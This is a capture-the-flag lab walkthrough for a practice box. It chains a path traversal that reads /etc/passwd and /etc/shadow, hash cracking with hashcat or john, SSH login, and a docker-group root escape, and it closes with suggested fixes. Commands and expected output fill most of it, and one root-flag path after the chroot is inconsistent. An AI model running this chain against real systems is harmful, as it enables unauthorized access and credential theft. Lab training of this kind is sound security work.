# BOX 04: SHADOWREALM - Walkthrough

Difficulty: MEDIUM
Target: 10.10.10.4
Type: Linux + Docker

## Overview

A web application with path traversal vulnerability leading to credential
extraction, hash cracking, and Docker group escape for root access.

Attack chain: Path Traversal -> /etc/shadow -> Hash Cracking -> SSH -> Docker Escape

## Phase 1: RECON

**Goal:** Scan for open services and enumerate directories.

**Step 1 - Port scan:**
```
nmap -sC -sV 10.10.10.4
```

**Expected output:**
```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.4p1
80/tcp open  http    Apache/2.4.52
```

**Step 2 - Find directories:**
```
gobuster dir -u http://10.10.10.4 -w /usr/share/wordlists/dirb/common.txt
```

**Expected output:**
```
/admin       (Status: 403)
/uploads     (Status: 200)
/images      (Status: 200)
/.git        (Status: 200)
```

---

## Phase 2: ENUM

**Goal:** Find path traversal and read sensitive files.

**Step 1 - Find the LFI vulnerability:**
```
curl 'http://10.10.10.4/view?file=../../etc/passwd'
```

**Expected output:**
```
root:x:0:0:root:/root:/bin/bash
developer:x:1000:1000::/home/developer:/bin/bash
```

**Step 2 - Read /etc/shadow:**
```
curl 'http://10.10.10.4/view?file=../../etc/shadow'
```

**Expected output:**
```
root:$6$xyz$unscrabble:18000:0:99999:7:::
developer:$6$abc$developerpass:18000:0:99999:7:::
```

**What you found:** Password hashes for cracking!

---

## Phase 3: VULN_ASSESS

**Goal:** Crack hashes and find group memberships.

**Step 1 - Crack the developer hash:**
```
hashcat -m 1800 shadow.txt /usr/share/wordlists/rockyou.txt
```

Or use john:
```
john --wordlist=/usr/share/wordlists/rockyou.txt shadow.txt
```

**Result:** developer password = `developerpass`

**Step 2 - Check group memberships:**
```
id developer
```

**Important finding:** developer is in the `docker` group!

---

## Phase 4: EXPLOIT

**Goal:** SSH in and capture user flag.

**Step 1 - SSH with cracked password:**
```
ssh developer@10.10.10.4
```

Password: `developerpass`

**Step 2 - Read user flag:**
```
cat /home/developer/user.txt
```

**Flag:** `FLAG{p4th_tr4v3rs4l_t0_sh4d0w}`

---

## Phase 5: PRIVESC

**Goal:** Escape Docker to get root.

**Why this works:** The developer user is in the docker group, which means
they can run Docker containers. We can mount the host filesystem and
escape to root.

**Step 1 - Mount host filesystem:**
```
docker run -v /:/mnt --rm -it alpine chroot /mnt sh
```

This command:
- Creates a container
- Mounts the host root filesystem to /mnt
- Chroots into it (giving us root on the host)

**Step 2 - Read root flag:**
```
cat /mnt/root/root.txt
```

**Flag:** `FLAG{d0ck3r_3sc4p3_t0_r00t}`

---

## Phase 6: REPORT

**Goal:** Document your findings.

```
notebook add "Path traversal via /view?file=../../etc/shadow"
notebook add "Developer hash cracked: developerpass"
notebook add "Docker group membership allows host filesystem mount"
```

---

## Key Concepts

- **Path Traversal (LFI):** Using ../ to read files outside the web root
- **Shadow File:** Contains password hashes for all users
- **Hash Cracking:** Using wordlists to recover passwords from hashes
- **Docker Escape:** Abusing docker group to mount host filesystem

## Summary

| Vulnerability | Impact | Fix |
|--------------|--------|-----|
| Path traversal | Read any file on system | Input sanitization |
| Weak passwords | Hash cracking | Strong password policy |
| Docker group abuse | Full root access | Restrict docker group |
